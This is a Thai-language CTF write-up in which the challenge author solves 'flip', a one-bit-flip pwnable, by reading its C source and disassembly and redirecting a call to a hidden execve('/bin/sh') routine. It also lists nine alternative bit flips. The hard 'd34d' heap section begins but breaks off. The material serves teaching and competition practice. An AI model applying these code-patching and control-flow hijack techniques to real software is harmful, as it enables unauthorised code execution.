---
title: "WTCTT2026: Reverse Engineering & Pwnable writeup"
date: 2026-12-27
category: Writeup
tags: []
draft: false
cover: /images/posts/wtctt2026-reverse-engineering-pwnable-writeup/wtctt2026-reverse-engineering-pwnable-writeup-7.png
downloads:
  - name: flip.zip
    url: /downloads/posts/wtctt2026-reverse-engineering-pwnable-writeup/flip.zip
  - name: d34d.zip
    url: /downloads/posts/wtctt2026-reverse-engineering-pwnable-writeup/d34d.zip
---

> รู้สึกแปลก ๆ จังเลย ไม่ได้เขียน writeup นาน 555

สวัสดีครับ! วันนี้ผมจะมาเฉลยโจทย์ Reverse Engineering & Pwnable ข้อ `Medium` และ `Hard` ของงาน [Women Thailand Cyber Top Talent 2026](https://www.facebook.com/share/p/1FgWvXig7r/) ที่จัดขึ้นเมื่อวานนี้ครับ

เป็นข้อที่ผมออกเองครับ ~ทำไมถึงไม่มีใครเชื่อว่าโจทย์ง่าย 555~

ปุ่มโหลดโจทย์อยู่ด้านล่างสุดนะครับ ^^
# flip - medium
![wtctt2026 reverse engineering pwnable writeup 1](/images/posts/wtctt2026-reverse-engineering-pwnable-writeup/wtctt2026-reverse-engineering-pwnable-writeup-1.png)
เบื้องต้น มีไฟล์ `flip`, `stage2` และ `flip.c` ที่เป็น Source code ของไฟล์ `flip` มาให้ \
เรามาลองอ่านกันว่าโปรแกรมตัวนี้ทำอะไร

```c collapse={1-144}
#define _GNU_SOURCE
#include <elf.h>
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>

#define PAGE 4096ul
#define MAX_SEGMENTS 8

struct segment {
    uintptr_t start;
    uintptr_t end;
    int prot;
};

static struct segment segments[MAX_SEGMENTS];
static unsigned segment_count;
static uintptr_t image_base;
static uintptr_t image_end;

static void die(const char *message)
{
    printf("[-] %s\n", message);
    exit(1);
}

static const unsigned char *read_image(size_t *size)
{
    char path[PATH_MAX];
    ssize_t length = readlink("/proc/self/exe", path, sizeof path - 1);
    if (length < 0)
        die("Image not found.");
    path[length] = '\0';

    char *slash = strrchr(path, '/');
    if (slash == NULL || (size_t)(slash - path) + sizeof "/stage2" > sizeof path)
        die("Image not found.");
    strcpy(slash, "/stage2");

    int fd = open(path, O_RDONLY | O_CLOEXEC);
    struct stat st;
    if (fd < 0 || fstat(fd, &st) != 0 || st.st_size < (off_t)sizeof(Elf64_Ehdr))
        die("Image not found.");

    void *file = mmap(NULL, (size_t)st.st_size, PROT_READ, MAP_PRIVATE, fd, 0);
    if (file == MAP_FAILED)
        die("Image not found.");
    close(fd);
    *size = (size_t)st.st_size;
    return file;
}

static uintptr_t map_image(const unsigned char *file, size_t size)
{
    const Elf64_Ehdr *eh = (const Elf64_Ehdr *)file;
    if (memcmp(eh->e_ident, ELFMAG, SELFMAG) != 0 ||
        eh->e_ident[EI_CLASS] != ELFCLASS64 ||
        eh->e_ident[EI_DATA] != ELFDATA2LSB ||
        eh->e_type != ET_EXEC || eh->e_machine != EM_X86_64 ||
        eh->e_phentsize != sizeof(Elf64_Phdr) ||
        eh->e_phoff > size ||
        eh->e_phnum > (size - eh->e_phoff) / sizeof(Elf64_Phdr))
        die("Bad image.");

    const Elf64_Phdr *ph = (const Elf64_Phdr *)(file + eh->e_phoff);
    uintptr_t lo = UINTPTR_MAX, hi = 0;

    for (unsigned i = 0; i < eh->e_phnum; i++) {
        if (ph[i].p_type != PT_LOAD || ph[i].p_memsz == 0)
            continue;
        if (segment_count == MAX_SEGMENTS ||
            ph[i].p_filesz > ph[i].p_memsz ||
            ph[i].p_offset > size || ph[i].p_filesz > size - ph[i].p_offset ||
            ph[i].p_vaddr < 0x10000 ||
            ph[i].p_memsz > 0x10000000 ||
            ph[i].p_vaddr > 0x7fffffff)
            die("Bad image.");

        struct segment *s = &segments[segment_count++];
        s->start = ph[i].p_vaddr & ~(PAGE - 1);
        s->end = (ph[i].p_vaddr + ph[i].p_memsz + PAGE - 1) & ~(PAGE - 1);
        s->prot = ((ph[i].p_flags & PF_R) ? PROT_READ : 0) |
                  ((ph[i].p_flags & PF_W) ? PROT_WRITE : 0) |
                  ((ph[i].p_flags & PF_X) ? PROT_EXEC : 0);
        if (s->start < lo)
            lo = s->start;
        if (s->end > hi)
            hi = s->end;
    }
    if (segment_count == 0)
        die("Bad image.");

    if (mmap((void *)lo, hi - lo, PROT_NONE,
             MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED_NOREPLACE, -1, 0) != (void *)lo)
        die("Cannot map image.");

    unsigned n = 0;
    for (unsigned i = 0; i < eh->e_phnum; i++) {
        if (ph[i].p_type != PT_LOAD || ph[i].p_memsz == 0)
            continue;
        const struct segment *s = &segments[n++];
        if (mprotect((void *)s->start, s->end - s->start, PROT_READ | PROT_WRITE) != 0)
            die("Cannot map image.");
        memcpy((void *)ph[i].p_vaddr, file + ph[i].p_offset, ph[i].p_filesz);
    }

    image_base = lo;
    image_end = hi;
    return eh->e_entry;
}

static int read_number(const char *prompt, unsigned long *value)
{
    char line[64];
    char *end;

    fputs(prompt, stdout);
    if (fgets(line, sizeof line, stdin) == NULL)
        return 0;
    if (line[0] < '0' || line[0] > '9')
        return 0;
    errno = 0;
    *value = strtoul(line, &end, 0);
    return errno == 0 && *end == '\n' && end[1] == '\0';
}

static unsigned char *flip_target(unsigned long offset)
{
    if (offset >= image_end - image_base)
        return NULL;
    uintptr_t address = image_base + offset;
    for (unsigned i = 0; i < segment_count; i++)
        if (address >= segments[i].start && address < segments[i].end)
            return (unsigned char *)address;
    return NULL;
}

int main(void)
{
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);

    puts("");
    puts("        f l i p");
    puts("   ─────────────────");
    puts("   One bit is enough.");
    puts("");

    size_t size;
    const unsigned char *file = read_image(&size);
    uintptr_t entry = map_image(file, size);
    munmap((void *)file, size);

    puts("[+] Image loaded.");
    printf("[+] Image size: 0x%lx\n", (unsigned long)(image_end - image_base));
    puts("[+] Remaining flips: 1");
    puts("");

    unsigned long offset, bit;
    unsigned char *target;
    if (!read_number("offset > ", &offset) || (target = flip_target(offset)) == NULL)
        die("Invalid offset.");
    if (!read_number("bit    > ", &bit) || bit > 7)
        die("Invalid bit.");

    *target ^= (unsigned char)(1u << bit);

    for (unsigned i = 0; i < segment_count; i++)
        if (mprotect((void *)segments[i].start, segments[i].end - segments[i].start,
                     segments[i].prot) != 0)
            die("Cannot protect image.");

    puts("");
    puts("[*] Bit flipped.");
    puts("[*] Starting image...");
    puts("");

    ((void (*)(void))entry)();
    return 0;
}

```
หลังจากอ่านโค้ดทั้งหมดคร่าว ๆ เราจะเข้าใจว่าโค้ดตัวนี้ทำหน้าที่ 
* [Manual Mapping](https://medium.com/@bassam.hossam69/the-art-of-manual-mapping-bypassing-the-windows-loader-for-stealthy-code-execution-a615c3572eaf)
* [บรรทัด 166-171] รับค่า Input เข้ามาเป็นตัวเลข 2 รอบ เป็น `offset` และ `bit`
* [บรรทัด 173] Flip bit ที่ `offset` ที่เราเลือกในตำแหน่ง `bit` ที่เราใส่เข้ามา



> [!NOTE] Manual Mapping
>  คือ การเอา `Binary` หรือโค้ดจากไฟล์ไปจัดวางใน `Memory` ให้พร้อมรันด้วยตัวเอง แทนที่จะให้ `OS` ทำให้ 
>
> `Program` ที่เราโหลด หรือ ติดตั้งในเครื่องคอมพิวเตอร์ของเรา ก่อนจะรันได้ต้องมีใครสักคนเอามันไปจัดวางใน `RAM` ให้ถูกตำแหน่งและเชื่อมกับสิ่งที่มันต้องใช้ ขั้นตอนจัดวางนี้เรียกว่า `mapping` ปกติ `OS` ทำให้ตอนเรากดเปิดโปรแกรม **ถ้าเราเขียนโค้ดทำเองก็คือ `manual mapping`**

![elfsection](/images/posts/wtctt2026-reverse-engineering-pwnable-writeup/elfsection.webp)

แต่ละช่วงของ Memory จะถูกแบ่งเป็น Segments ครับ โดยแต่ละอันก็จะมีหน้าที่ที่สำคัญแตกต่างกัน เช่น

- `.text` ใช้ในการเก็บโค้ดทั้งหมดที่ทำงานในโปรแกรม
- `.data` ใช้เก็บตัวแปร global/static ต่างๆ ที่กำหนดค่าเริ่มต้น (ที่สามารถอ่าน-เขียนได้)
- `.bss` ใช้เก็บตัวแปร global/static ต่างๆ ที่ไม่กำหนดค่าเริ่มต้น หรือ กำหนดเป็น 0

```c
int data_arr[10] = {1, 2, 3}; // -> .data
int bss_arr[20]; // -> .bss
static int zero_global = 0; // มักถูกจัดเข้า .bss (ขึ้นกับคอมไพเลอร์/แฟล็ก)
```
เป็นต้น โดยแต่ละ Segment จะมี Permission ที่แตกต่างกัน เช่น \
`.text` จะเป็น `(r-x)` คือ สามารถอ่าน และ รันโค้ดได้ \
`.data` จะเป็น `(rw-)` คือ สามารถอ่าน และ เขียนข้อมูลได้ 

โดยเราจะสังเกตได้ว่า ส่วนไหนที่รันโค้ดได้จะไม่สามารถเขียนข้อมูลลงไปได้

ถ้าเราสังเกตบรรทัดที่ `109`
```c startLineNumber=109 "PROT_READ | PROT_WRITE"
if (mprotect((void *)s->start, s->end - s->start, PROT_READ | PROT_WRITE) != 0)
            die("Cannot map image.");
```
โค้ดตัวนี้ปรับ Permission ในแต่ละ `Segment` ของ `Binary` ให้สามารถ `Read-Write` (อ่าน-เขียน)  ได้

และในส่วนของ `main` ลองกดดูทีละขั้นครับ ว่า Permission ของ `stage2` เปลี่ยนไปตอนไหน

```c startLineNumber=156
    size_t size;
    const unsigned char *file = read_image(&size);
    uintptr_t entry = map_image(file, size);
    munmap((void *)file, size);

    puts("[+] Image loaded.");
    printf("[+] Image size: 0x%lx\n", (unsigned long)(image_end - image_base));
    puts("[+] Remaining flips: 1");
    puts("");

    unsigned long offset, bit;
    unsigned char *target;
    if (!read_number("offset > ", &offset) || (target = flip_target(offset)) == NULL)
        die("Invalid offset.");
    if (!read_number("bit    > ", &bit) || bit > 7)
        die("Invalid bit.");

    *target ^= (unsigned char)(1u << bit);

    for (unsigned i = 0; i < segment_count; i++)
        if (mprotect((void *)segments[i].start, segments[i].end - segments[i].start,
                     segments[i].prot) != 0)
            die("Cannot protect image.");

    puts("");
    puts("[*] Bit flipped.");
    puts("[*] Starting image...");
    puts("");

    ((void (*)(void))entry)();
```
```memory
id: flip-main
title: stage2 ใน Memory
caption: `map_image` วาง `stage2` ลงใน Memory แล้ว แต่ทุก Segment ยังเป็น `rw-` อยู่ รวมถึงส่วนที่เป็นโค้ดด้วย
code: above
line: 158
[Permission ของ stage2]
.text | rw- | ของจริงต้องเป็น r-x #gold
.rodata | rw- | ของจริงต้องเป็น r--
--- โปรแกรมถามเราว่าจะแก้ byte ไหน (`offset`) และ bit ไหนใน byte นั้น (`bit`)
line: 168-171
--- แล้วก็สลับ bit นั้นให้เรา 1 ตัว จะเป็นโค้ดหรือข้อมูลก็แก้ได้หมด เพราะตอนนี้ยังเป็น `rw-`
line: 173
.text = rw- | เราแก้ตรงนี้ได้ 1 bit #red
--- พอแก้เสร็จ ค่อยคืน Permission ของจริงให้แต่ละ Segment
line: 175-178
.text = r-x | แก้ไม่ได้แล้ว #green
.rodata = r-- | แก้ไม่ได้แล้ว #green
--- สุดท้ายก็ jump ไปรัน `stage2` ที่ตอนนี้ไม่เหมือนไฟล์ต้นฉบับแล้ว 1 bit
line: 185
```

จุดสำคัญอยู่ที่ **ลำดับ** ครับ โปรแกรมให้เราแก้ **ก่อน** แล้วค่อยล็อค Permission ทีหลัง \
ปกติแล้ว `.text` เขียนไม่ได้ แต่ในจังหวะที่เรา flip มันยังเป็น `rw-` อยู่ เราเลยแก้ได้แม้กระทั่ง **โค้ด** ของ `stage2`

ส่วนบรรทัดที่ `173` คือตัวที่ flip bit ครับ

```c startLineNumber=173
    *target ^= (unsigned char)(1u << bit);
```

`1u << bit` คือ byte ที่มีเลข `1` อยู่ตัวเดียวในตำแหน่ง `bit` พอเอาไป `XOR` กับ byte เดิม bit ตรงนั้นจะสลับค่า (`0` เป็น `1`, `1` เป็น `0`) ส่วน bit อื่นอยู่เหมือนเดิม

สมมติ byte เดิมคือ `0x41` (ตัว `A`) แล้วเราใส่ `bit` เป็น `5` ลองกดที่ bit ตัวอื่นดูได้ครับ ว่าถ้าเลือก bit อื่นผลลัพธ์จะเป็นอะไร (แก้ได้ทีละ bit เหมือนในโจทย์)

```bits
title: flip ได้ 1 bit
value: 0x41
bit: 5
flips: 1
```

แค่ bit เดียว `A` ก็กลายเป็น `a` แล้ว

ทีนี้ถ้า byte นั้นไม่ใช่ตัวอักษร แต่เป็น **คำสั่ง(Instruction)** ของโปรแกรมล่ะ ? \
คำสั่ง Assembly ทุกตัวที่เราเห็น จริง ๆ แล้วใน Memory มันก็คือ byte ธรรมดานี่แหละครับ สมมติว่ามีโค้ดหน้าตาแบบนี้ (ตัวอย่างสมมตินะครับ ไม่ใช่โค้ดจาก `stage2`)

```asm
test eax, eax     ; 85 c0           eax เป็น 0 หรือเปล่า
jz   skip         ; 74 05           ถ้าเป็น 0 ให้กระโดดข้ามไปที่ skip
call win          ; e8 xx xx xx xx  ถ้าไม่เป็น 0 ถึงจะได้เรียก win
skip:
```

คำสั่ง `jz skip` เก็บอยู่ใน Memory เป็น 2 byte คือ `74 05` โดย `74` บอกว่าเป็นคำสั่ง `jz` ส่วน `05` บอกว่าให้ข้ามไป 5 byte (เท่ากับความยาวของ `call win` พอดี)

ลองกด flip byte `74` ดูทีละ bit ครับ ว่ามันจะกลายเป็นคำสั่งอะไร แล้วดู graph ข้างล่างไปด้วยว่าโปรแกรมจะวิ่งไปทางไหน (กดปุ่ม `eax เป็น 0` กับ `eax เป็น 1` เพื่อสลับดูทั้งสอง case ได้)

```bits
id: jz
title: byte แรกของ jz skip
value: 0x74
flips: 1
0x74 = `jz skip` กระโดดถ้าเป็น 0
0x75 = `jnz skip` กระโดดถ้าไม่เป็น 0
0x76 = `jbe skip` กระโดดถ้าน้อยกว่าหรือเท่ากับ
0x70 = `jo skip` กระโดดถ้า overflow
0x7c = `jl skip` กระโดดถ้าน้อยกว่า
0x64 = (prefix fs) คำสั่งถัดไปเพี้ยน
0x54 = (push rsp 1 byte) คำสั่งถัดไปเพี้ยน
0x34 = `xor al, 0x05` ไม่ใช่คำสั่ง jump แล้ว
0xf4 = `hlt` โปรแกรมพังทันที
```

```graph
title: โค้ดเดียวกัน มองแบบ graph
case eax เป็น 0: eax = 0
case eax เป็น 1: eax = 1

check:
    test eax, eax
    jz skip           @jz
    call win
skip:
    ret
```

เส้นสีเขียวคือทางที่ไปเมื่อ **กระโดด(jump)** เส้นสีแดงคือทางที่ไปเมื่อ **ไม่กระโดด** เหมือนใน IDA เลยครับ

ตัวที่น่าสนใจที่สุดคือ bit `0` ครับ `74` กลายเป็น `75` ซึ่งก็คือ `jnz` คำสั่งที่ทำงาน **ตรงข้าม** กับ `jz` พอดี

จากเดิมที่ `eax` เป็น `0` แล้วจะโดนข้าม `call win` ไป กลายเป็นว่า `eax` เป็น `0` แล้วได้เรียก `win` แทน เงื่อนไขทั้งอันกลับด้านด้วยการแก้แค่ bit เดียว\
เหมือนกับที่โปรแกรมบอกไว้ตอนเปิดว่า `One bit is enough.` ครับ

> [!TIP]
> `offset` ที่เราใส่ ไม่ใช่ offset ในไฟล์ `stage2` นะครับ แต่นับจากจุดเริ่มของ `stage2` ใน Memory (`image_base`) ดูได้จาก `flip_target` ที่เอา `image_base + offset` ไปเช็คว่าอยู่ใน Segment ไหนสักอันหรือเปล่า

> [!IMPORTANT] สรุปโจทย์
> เราแก้ `stage2` ได้ **1 bit** ตรงไหนก็ได้ ก่อนที่มันจะถูกรัน \
> คำถามที่เหลือคือ **bit ไหน** ที่แก้แล้วได้ flag ? งั้นเราไปดูกันต่อว่า `stage2` ทำอะไร

## stage2 คืออะไร

เริ่มจากดูก่อนว่ามันเป็นไฟล์แบบไหนครับ

![wtctt2026 reverse engineering pwnable writeup 3](/images/posts/wtctt2026-reverse-engineering-pwnable-writeup/wtctt2026-reverse-engineering-pwnable-writeup-3.png)

มีสองเรื่องที่ต้องจำไว้ครับ

- `stripped` คือไม่มีชื่อ function เหลืออยู่เลย เราต้องอ่านจาก address เอาเอง
- `No PIE (0x400000)` คือ `stage2` จะถูกวางที่ `0x400000` เสมอ เพราะฉะนั้น `image_base` ใน `flip.c` ก็คือ `0x400000` และ `offset` ที่ต้องใส่ก็คือ **address ลบด้วย `0x400000`** นั่นเอง

ต่อมาลองรันดูครับ โปรแกรมบังคับให้ flip ก่อนเสมอ เราเลย flip ตรงที่ไม่มีผลอะไรไปก่อน เช่น `offset` `8` ซึ่งเป็น byte ใน ELF header ที่ไม่มีใครใช้ตอนรัน

```console title="ลองเล่นดูก่อน" "locked" "service mode disabled by vendor"
$ ./flip

        f l i p
   ─────────────────
   One bit is enough.

[+] Image loaded.
[+] Image size: 0x3000
[+] Remaining flips: 1

offset > 8
bit    > 0

[*] Bit flipped.
[*] Starting image...

  System Diagnostic Utility v2.0
  Type help.

diag> help
  status  logs  selftest  exit
diag> status
  uptime    : 412 days
  storage   : degraded
  service   : locked
diag> logs
  [0001] power restored
  [0002] image verified
  [0003] service mode disabled by vendor
diag> selftest
  [ OK ] memory
  [ OK ] storage
  [ OK ] console
diag> flag
  Unknown command.
diag> exit
```

`stage2` เป็นโปรแกรมที่รับคำสั่งได้ 4 ตัวคือ `status`, `logs`, `selftest` และ `exit` ไม่มีคำสั่งไหนให้ flag เลย \
แต่มีคำใบ้อยู่สองบรรทัดครับ `service : locked` กับ `service mode disabled by vendor` แปลว่าโปรแกรมนี้น่าจะมี **service mode** ซ่อนอยู่ แค่ถูกปิดไว้

ลองดู string ทั้งหมดในไฟล์ครับ

```console title="string ใน stage2" "[service] Maintenance shell enabled." "/bin/sh"
$ strings -n 6 stage2
  uptime    : 412 days
  storage   : degraded
  service   : locked
  [0001] power restored
  [0002] image verified
  [0003] service mode disabled by vendor
  System Diagnostic Utility v2.0
  Type help.
  status  logs  selftest  exit
  [service] Maintenance shell enabled.
  [ OK ] memory
  [ OK ] storage
  [ OK ] console
diag> 
status
selftest
  Unknown command.
/bin/sh
GCC: (Ubuntu 15.2.0-16ubuntu1) 15.2.0
.shstrtab
.rodata
.comment
```

เจอของที่ไม่เคยเห็นตอนรันเล่น ๆ สองตัวครับ `[service] Maintenance shell enabled.` กับ `/bin/sh` นี่แหละ service mode ที่เราตามหา

## Function ที่ไม่มีใครเรียก

เรากด `Shift + F12` ใน IDA ครับ
![wtctt2026 reverse engineering pwnable writeup 4](/images/posts/wtctt2026-reverse-engineering-pwnable-writeup/wtctt2026-reverse-engineering-pwnable-writeup-4.png)

`/bin/sh` เป็น string ที่ปกติไม่ควรจะอยู่ใน Binary เลย แปลกมาก ๆ เราลองกดเข้าไปครับ
เอาเมาส์จิ้มที่ `aBinSh` แล้วกด `x`
![wtctt2026 reverse engineering pwnable writeup 5](/images/posts/wtctt2026-reverse-engineering-pwnable-writeup/wtctt2026-reverse-engineering-pwnable-writeup-5.png)

จะขึ้นหน้าต่างแบบนี้มาเป็น `xrefs` ครับ เอาไว้ดูว่ามีโค้ดส่วนไหนดึง address นี้ไปใช้บ้าง
![wtctt2026 reverse engineering pwnable writeup 6](/images/posts/wtctt2026-reverse-engineering-pwnable-writeup/wtctt2026-reverse-engineering-pwnable-writeup-6.png)

เรามาดูโค้ดตัวนี้กันครับ
```asm {4-8}
loc_401280:                             ; CODE XREF: .text:0000000000401211↑j
	mov     edi, offset aServiceMainten ; "  [service] Maintenance shell enabled."...
	call    sub_401000
	mov     eax, 3Bh ; ';'
	mov     edi, offset aBinSh ; "/bin/sh"
	xor     edx, edx
	mov     esi, offset off_4021A0 ; "/bin/sh"
	syscall                 ; LINUX - sys_execve
	mov     eax, 3Ch ; '<'
	mov     edi, 1
	mov     rsi, rdx
	syscall                 ; LINUX - sys_exit
	retn
```
ตรงส่วนที่ผม Highlight ไว้ `eax` = `0x3b` ซึ่งถ้าเราดูตาม syscall table [^syscall] ก็จะเห็นว่าเป็น `sys_execve` ที่ใช้ในการรันโปรแกรมโดยมี `edi` เป็น pointer ไปที่ `/bin/sh` ซึ่งใช้ในการเปิด shell ได้ตรง ๆ

> [!IMPORTANT] โจทย์จริง ๆ ของข้อนี้
> หา **1 bit** ที่แก้แล้วทำให้โปรแกรมวิ่งไปถึง `0x401280` ให้ได้

## ส่วนที่รับคำสั่ง

ถ้าจะเปลี่ยนเส้นทางของโปรแกรม เราต้องรู้ก่อนว่าปกติมันวิ่งยังไง ตรงนี้คือ loop ที่รับคำสั่งของ `stage2` ครับ ผมตั้งชื่อให้แต่ละ block เองจะได้อ่านง่าย (เหมือนเวลากด rename ใน IDA) และ ตัด `nop` ที่เป็น padding ออก

กดปุ่ม `พิมพ์ selftest` กับ `พิมพ์ exit` เพื่อดูว่าแต่ละคำสั่งวิ่งผ่าน block ไหนบ้างครับ

```graph
title: loop รับคำสั่งของ stage2
path พิมพ์ selftest: prompt > is_help > is_status > is_logs > is_selftest > do_selftest > prompt
path พิมพ์ exit: prompt > is_help > is_status > is_logs > is_selftest > is_exit > do_exit

prompt:
  401130:  mov    edi,0x402153          ; "diag> "
  401135:  call   0x401000              ; print
  40113a:  mov    esi,0x40
  40113f:  mov    rdi,rsp
  401142:  call   0x401080              ; อ่าน 1 บรรทัด
  401147:  test   eax,eax
  401149:  je     0x401200
is_help:
  40114f:  mov    esi,0x40215a          ; "help"
  401154:  mov    rdi,rsp
  401157:  call   0x401030              ; เทียบ string
  40115c:  test   eax,eax
  40115e:  je     0x401170
do_help:
  401160:  mov    edi,0x4020d8
  401165:  call   0x401000
  40116a:  jmp    0x401130
is_status:
  401170:  mov    esi,0x40215f          ; "status"
  401175:  mov    rdi,rsp
  401178:  call   0x401030
  40117d:  test   eax,eax
  40117f:  je     0x401190
do_status:
  401181:  call   0x4010f0
  401186:  jmp    0x401130
is_logs:
  401190:  mov    esi,0x402166          ; "logs"
  401195:  mov    rdi,rsp
  401198:  call   0x401030
  40119d:  test   eax,eax
  40119f:  je     0x4011b0
do_logs:
  4011a1:  call   0x401100
  4011a6:  jmp    0x401130
is_selftest:
  4011b0:  mov    esi,0x40216b          ; "selftest"
  4011b5:  mov    rdi,rsp
  4011b8:  call   0x401030
  4011bd:  test   eax,eax
  4011bf:  je     0x4011d0
do_selftest:
  4011c1:  call   0x4012c0              @call
  4011c6:  jmp    0x401130
is_exit:
  4011d0:  mov    esi,0x402174          ; "exit"
  4011d5:  mov    rdi,rsp
  4011d8:  call   0x401030
  4011dd:  test   eax,eax
  4011df:  jne    0x401200
is_empty:
  4011e1:  cmp    BYTE PTR [rsp],0x0
  4011e5:  je     0x401130
unknown:
  4011eb:  mov    edi,0x402179          ; "Unknown command."
  4011f0:  call   0x401000
  4011f5:  jmp    0x401130
do_exit:
  401200:  xor    edi,edi
  401202:  mov    eax,0x3c
  401207:  mov    rsi,rdi
  40120a:  mov    rdx,rdi
  40120d:  syscall
  40120f:  ud2
```

โครงมันซ้ำ ๆ กันครับ อ่านคำสั่งมา 1 บรรทัด แล้วเอาไปเทียบกับ `help`, `status`, `logs`, `selftest` และ `exit` ทีละตัว ตรงกับตัวไหนก็ `call` function ของคำสั่งนั้น แล้ววนกลับไปรับคำสั่งใหม่

สังเกตว่าแต่ละคำสั่งจบที่ `call` ไปยัง function ของมันเอง เช่น `selftest` คือ `call 0x4012c0` ถ้าเราทำให้ `call` สักตัวชี้ไปที่ `0x401280` แทนได้ ก็ไม่ต้องไปยุ่งกับ `exit` หรือ `ud2` เลย

## 1 bit ที่ใช่

มาดู byte ของ `call` ตัวนั้นกันครับ

```console title="call ของ selftest" {3}

  4011bf:	74 0f                	je     0x4011d0
  4011c1:	e8 fa 00 00 00       	call   0x4012c0
  4011c6:	e9 65 ff ff ff       	jmp    0x401130
```

คำสั่ง `call` ตัวนี้ยาว 5 byte คือ `e8 fa 00 00 00`

- `e8` บอกว่าเป็นคำสั่ง `call`
- อีก 4 byte ที่เหลือ **ไม่ใช่ address ปลายทาง** แต่เป็น **ระยะห่าง** จากคำสั่งถัดไปถึงปลายทาง เก็บแบบ little endian ก็คือ `0x000000fa`

คำสั่งถัดไปอยู่ที่ `0x4011c6` เพราะฉะนั้น

| | ระยะห่าง | ปลายทาง |
|:---|:---|:---|
| ของเดิม | `0xfa` | `0x4011c6 + 0xfa = 0x4012c0` (`selftest`) |
| ที่เราอยากได้ | `0x401280 - 0x4011c6 = 0xba` | `0x401280` (เปิด shell) |

เราต้องเปลี่ยน `0xfa` ให้เป็น `0xba` \
ลองกดเล่น ๆ ข้างล่างนี้ดูครับว่าต้อง flip bit ไหน แล้วดูคำสั่ง `call` ใน block ข้างล่างไปด้วย (ใน graph ใหญ่ข้างบนก็เปลี่ยนตามเหมือนกัน)

```bits
id: call
title: byte ที่ 0x4011c2
value: 0xfa
flips: 1
0xfa = `call 0x4012c0` selftest ตัวจริง
0xba = `call 0x401280` function ที่เปิด shell
0x7a = `call 0x401240` ลงกลาง nop แล้วไหลไปถึง 0x401280
0xf2 = `call 0x4012b8` ลงที่ nop หน้า selftest ทำงานเหมือนเดิม
0xfb = `call 0x4012c1` ลงกลางคำสั่ง โปรแกรมพัง
0xf8 = `call 0x4012be` ลงกลางคำสั่ง โปรแกรมพัง
0xfe = `call 0x4012c4` ลงกลางคำสั่ง โปรแกรมพัง
0xea = `call 0x4012b0` ลงกลางคำสั่ง โปรแกรมพัง
0xda = `call 0x4012a0` ลงกลางคำสั่ง โปรแกรมพัง
```

```graph
title: block do_selftest
do_selftest:
  4011c1:  call   0x4012c0              @call
  4011c6:  jmp    0x401130
```

`0xfa` กับ `0xba` ต่างกันแค่ **bit 6** ตัวเดียวครับ

เหลือแค่หา `offset` byte `fa` อยู่ถัดจาก `e8` ซึ่งอยู่ที่ `0x4011c1` มันเลยอยู่ที่ `0x4011c2`

> `offset` = `0x4011c2 - 0x400000` = **`0x11c2`** \
> `bit` = **`6`**

## ได้ shell
![wtctt2026 reverse engineering pwnable writeup 7](/images/posts/wtctt2026-reverse-engineering-pwnable-writeup/wtctt2026-reverse-engineering-pwnable-writeup-7.png)


คำสั่ง `selftest` ที่เคยพิมพ์ `[ OK ]` สามบรรทัด กลายเป็นคำสั่งเปิด shell ไปแล้วครับ (ตัวอย่างนี้รันในเครื่องตัวเอง flag เลยเป็นของปลอม ถ้าต่อไปที่ server ของงาน flag จะอยู่ที่ `/flag.txt`)

## ทางอื่นที่ได้เหมือนกัน

ข้อนี้ไม่ได้มีคำตอบเดียวครับ ถ้าลองไล่ flip ทุก bit ของข้อมูลใน `stage2` ทั้ง 11,472 แบบ จะมีอยู่ **9 แบบ** ที่ได้ shell

เหตุผลคือถัดจาก `ud2` ที่ `0x401211` มี `jmp 0x401280` วางอยู่ (ปกติไม่มีทางวิ่งมาถึง เพราะ `exit` จบโปรแกรมไปก่อน) และตั้งแต่ `0x401213` ถึง `0x40127f` เป็น `nop` ล้วน ๆ ถ้าทำให้โปรแกรมไปตกตรงไหนก็ได้ในช่วงนี้ มันจะไหลลงไปถึง `0x401280` เอง

| `offset` | `bit` | byte | คำสั่งเปลี่ยนเป็น | พิมพ์ | ทำไมถึงได้ |
|:---|:---|:---|:---|:---|:---|
| `0x11c2` | 6 | `fa` → `ba` | `call 0x401280` | `selftest` | เรียก function เปิด shell ตรง ๆ |
| `0x11c2` | 7 | `fa` → `7a` | `call 0x401240` | `selftest` | ตกกลาง `nop` แล้วไหลไปถึง |
| `0x11e0` | 5 | `1f` → `3f` | `jne 0x401220` | `exit` | ตกกลาง `nop` แล้วไหลไปถึง |
| `0x11e0` | 6 | `1f` → `5f` | `jne 0x401240` | `exit` | ตกกลาง `nop` แล้วไหลไปถึง |
| `0x1208` | 3 | `89` → `81` | `cmp rsi, 0xffa8948` | `exit` | คำสั่งยาวขึ้นจนกลืนครึ่งแรกของ `syscall` ส่วนที่เหลือกลายเป็นคำสั่งบวกเลขที่กลืน `ud2` กับ `jmp` |
| `0x120a` | 7 | `48` → `c8` | `enter` | `exit` | แบบเดียวกัน `syscall` กับ `ud2` หายไป |
| `0x120b` | 3 | `89` → `81` | `cmp rdx, 0xb0f050f` | `exit` | กลืน `syscall` กับ `ud2` พอดี เหลือ `jmp 0x401280` ให้รัน |
| `0x120d` | 6 | `0f` → `4f` | `add rax, 0x6deb0b0f` | `exit` | `syscall` กลายเป็นคำสั่งบวกเลข ที่กลืน `ud2` กับ `jmp` ไปด้วย |
| `0x120e` | 7 | `05` → `85` | `jne 0x6e2b1d22` | `exit` | `syscall` กลายเป็น `jne` ที่ไม่กระโดด และกลืน `ud2` กับ `jmp` ไปด้วย |

ห้าแบบหลังน่าสนใจตรงที่มันไม่ได้แก้ปลายทางของอะไรเลยครับ แต่ทำให้คำสั่ง **ยาวขึ้น** จน byte ของคำสั่งถัดไปถูกอ่านเป็นตัวเลขของคำสั่งก่อนหน้าแทน `exit` กับ `ud2` ที่ขวางอยู่เลยหายไปทั้งคู่ด้วย bit เดียว

ง่ายจริง ๆ นะเธอ ทำไมไม่เชื่อกัน T-T

# d34d - Hard
![wtctt2026 reverse engineering pwnable writeup 8](/images/posts/wtctt2026-reverse-engineering-pwnable-writeup/wtctt2026-reverse-engineering-pwnable-writeup-8.png)

> โจทย์ข้อนี้ให้ Source มาแล้วนะครับ ผมคิดว่าเลยไม่ยากมาก ;-;

อ่าน Source แล้วจะเห็นว่าโปรแกรมนี้เป็น Menu Heap ครับ และก่อนจะเข้าเมนู มันเอา flag มาวางไว้ใน Memory ให้เราแล้ว

```c title="main.c" startLineNumber=35 "0xDEADBEEF000" "flag + 0x20"
